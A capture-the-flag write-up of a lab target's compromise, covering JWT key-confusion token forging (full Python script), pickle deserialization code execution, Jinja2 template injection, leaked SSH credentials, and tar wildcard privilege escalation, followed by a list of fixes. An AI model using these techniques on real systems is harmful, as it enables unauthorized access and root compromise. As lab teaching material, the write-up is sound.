# Merebe Defense System

- **Category:** Boot2Root / Web & Internal Services
- **Target:** `10.231.30.166` (VPN via `buna-lab`)
- **Flag format:** `bunabyte{...}`

## Overview

The brief was simple: a forward logistics detachment went dark after flagging "irregular sync traffic" on Mereb Defense Systems' asset-tracking portal. The portal also published how it verifies sessions, which is rarely a good sign. The goal was to get inside, see what was exposed on the sync pipeline, and check whether the detachment's chain of custody could still be trusted.

## Recon

After bringing up the WireGuard tunnel (`buna-lab`), I ran a full TCP port scan:

```bash
nmap -sS -Pn -T4 -p- --min-rate 1000 10.231.30.166
```

Three ports came back open:

| Port | Service |
| --- | --- |
| `2381/tcp` | OpenSSH 9.2p1 (Debian) |
| `6281/tcp` | HTTP (Werkzeug/2.2.2, Python 3.11.2) — asset-tracking portal |
| `8990/tcp` | Custom TCP service (asset sync listener) |

## 1. Portal Auth Bypass (JWT Key Confusion)

Browsing port `6281` turned up a small portal with `/`, `/login`, `/dashboard`, `/api/login`, `/api/units/<unit>/manifest`, `/admin`, and `/api/public-key.pem`.

The dashboard reads claims from the JWT in `localStorage.mereb_token` and passes the Bearer token when fetching unit manifests. Checking the server code later confirmed the bug in `decode_token()` (`/opt/mereb/app/app.py`): it accepted both `RS256` and a legacy `HS256` path, and the `HS256` branch reused the **published RSA public key PEM** as the HMAC secret.

Because `/api/public-key.pem` was public, I could mint an admin token (`alg: HS256`, `role: admin`, `unit: UNIT-01`) signed with the public key itself.

```python
import base64, hashlib, hmac, json, requests

pub = requests.get("http://10.231.30.166:6281/api/public-key.pem").content

def b64url(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")))
payload = b64url(json.dumps({"user": "admin", "role": "admin", "unit": "UNIT-01"}, separators=(",", ":")))
sig = base64.urlsafe_b64encode(
    hmac.new(pub, f"{header}.{payload}".encode(), hashlib.sha256).digest()
).rstrip(b"=").decode()

token = f"{header}.{payload}.{sig}"
```

That token gave me access to `/admin` and `/api/units/UNIT-01/manifest`. The `UNIT-01` manifest had an engineering note mentioning that the sync listener on port `8990` deserializes incoming Python `pickle` records with no signature check (ticket `MRB-412`, deprioritized), plus a base64 sample record.

## 2. Sync Pipeline (Unsafe Deserialization)

Sending raw HTTP text to port `8990` immediately returned:

```text
sync error: A load persistent id instruction was encountered,
but no persistent_load function was specified.
```

That matched the note. `vendor_sync.py` reads raw bytes from the socket, calls `pickle.loads(data)` with no auth or integrity check, and sends back `synced: {record}`.

Because the response prints the returned object, a small test payload executing `id` confirmed code execution as `sync-svc`:

```text
synced: uid=999(sync-svc) gid=999(sync-svc) groups=999(sync-svc)
```

From that context I read the breach flag at `/opt/mereb/.breach_flag`:

```text
bunabyte{****************}
```

## 3. Internal Pivot (Report Engine SSTI)

Checking running processes showed an internal Flask app (`report_engine.py`) bound to `127.0.0.1:7443` under `report-svc`:

```text
root        11  /usr/sbin/cron -f
sync-svc    12  /usr/bin/python3 /opt/mereb/app/app.py            (:6281)
report-svc  13  /usr/bin/python3 /opt/mereb/app/report_engine.py  (127.0.0.1:7443)
root        14  sshd: /usr/sbin/sshd -D -e                        (:2381)
sync-svc    15  /usr/bin/python3 /opt/mereb/app/vendor_sync.py    (:8990)
```

Its `/report` endpoint interpolates the `name` query parameter straight into `render_template_string()`, leaving it open to Jinja2 server-side template injection. Testing `{{7*7}}` from the host returned `<h1>49</h1>`.

Using template evaluation as `report-svc`, I read `/opt/report-engine/config.ini` (readable by `report-svc`), which held SSH credentials for `surafel`:

```ini
user = surafel
password = Surafel#Ops2025!
```

## 4. User Access

Logging in over SSH on port `2381` with those credentials worked:

```bash
ssh -p 2381 surafel@10.231.30.166
```

User flag at `/home/surafel/user.txt`:

```text
bunabyte{****************}
```

## 5. Privilege Escalation (Tar Wildcard in Root Cron)

Checking `/etc/cron.d/mereb-sync` turned up a job running every minute as `root`:

```cron
* * * * * root /bin/bash /opt/mereb/scripts/nightly-sync.sh
```

The script changed into `/opt/mereb/assets` and ran:

```bash
tar czf "/opt/mereb/backups/assets-$(date +%s).tar.gz" * 2>/dev/null
```

Because `/opt/mereb/assets` was group-writable by `surafel` (`drwxrwxr-x root:surafel`) and `tar` expanded an unquoted `*`, filenames starting with `--` were parsed as options. Placing a script in `/opt/mereb/assets` along with `--checkpoint=1` and `--checkpoint-action=exec=sh pwn.sh` caused the root cron job to copy `/root/root.txt` to a readable location on the next minute.

Root flag (`/root/root.txt`):

```text
bunabyte{****************}
```

## Flags

| Stage | Flag | Path |
| --- | --- | --- |
| Breach | `bunabyte{****************}` | `/opt/mereb/.breach_flag` |
| User | `bunabyte{****************}` | `/home/surafel/user.txt` |
| Root | `bunabyte{****************}` | `/root/root.txt` |

## Chain of Custody Answer

No — the chain of custody is completely broken from top to bottom. Any unauthenticated host that can reach port `8990` can run code as `sync-svc` and tamper with synced records, and the weaknesses across the portal, internal report engine, and root backup job allow a full path to `root`.

| Layer | Issue |
| --- | --- |
| Portal auth | `HS256` fallback reuses the published RSA public key as the HMAC secret |
| Info leak | `UNIT-01` manifest exposes internal sync protocol details |
| Sync listener | Unauthenticated `pickle.loads()` over TCP (`:8990`) |
| Internal service | Unsanitized `render_template_string()` in loopback report engine (`:7443`) |
| Credentials | Plaintext ops password readable by `report-svc` in `/opt/report-engine/config.ini` |
| Root cron | Unquoted `tar *` in a directory writable by `surafel` |

## Fixes Worth Making

- Drop pickle-over-TCP and move to schema-validated JSON/protobuf with authentication and integrity checks (mTLS or HMAC).
- Remove the `HS256` fallback and enforce `RS256` strictly through a vetted JWT library.
- Rotate the JWT keypair and `surafel` credentials, and audit synced manifests/backups for tampering.
- Pass user input to static Jinja2 templates instead of formatting it into `render_template_string()`.
- Stop running `tar *` in a non-root-writable directory; fix ownership and pass explicit file lists (`--null -T`) or put `--` before paths.
- Restrict ports `8990` and `7443` and limit SSH access.
